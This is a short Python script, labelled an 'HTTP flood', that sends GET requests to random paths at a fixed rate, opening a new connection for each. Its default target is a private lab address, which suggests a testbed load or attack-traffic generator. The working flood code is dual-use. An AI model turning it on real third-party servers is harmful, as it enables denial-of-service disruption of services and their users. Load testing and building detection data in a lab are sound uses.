#!/usr/bin/env python3
"""HTTP flood: a new TCP connection per request at a fixed request rate, random endpoints.
Prints a summary (sent, completed, failed) at the end."""
import argparse
import asyncio
import random
import time

PATHS = ["/", "/item/{}", "/search?q=x{}", "/item/{}", "/"]


async def one(host, rng, stats, timeout):
    path = rng.choice(PATHS).format(rng.randint(1, 10000))
    try:
        r, w = await asyncio.wait_for(asyncio.open_connection(host, 80), timeout)
        w.write(f"GET {path} HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n".encode())
        await w.drain()
        await asyncio.wait_for(r.read(), timeout)
        w.close()
        stats["ok"] += 1
    except (OSError, asyncio.TimeoutError):
        stats["fail"] += 1


async def main(a):
    rng = random.Random(a.seed)
    stats = {"sent": 0, "ok": 0, "fail": 0}
    tasks = set()
    t0 = time.time()
    while time.time() - t0 < a.duration:
        t = asyncio.create_task(one(a.server, rng, stats, a.timeout))
        tasks.add(t)
        t.add_done_callback(tasks.discard)
        stats["sent"] += 1
        nxt = t0 + stats["sent"] / a.rate
        await asyncio.sleep(max(0, nxt - time.time()))
    if tasks:
        await asyncio.wait(tasks, timeout=a.timeout + 1)
    print(f"http_flood rate={a.rate} sent={stats['sent']} ok={stats['ok']} fail={stats['fail']} "
          f"achieved={stats['sent'] / (time.time() - t0):.1f}/s", flush=True)


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--server", default="10.0.0.9")
    ap.add_argument("--rate", type=float, default=50)
    ap.add_argument("--duration", type=float, default=300)
    ap.add_argument("--timeout", type=float, default=3)
    ap.add_argument("--seed", type=int, default=0)
    asyncio.run(main(ap.parse_args()))
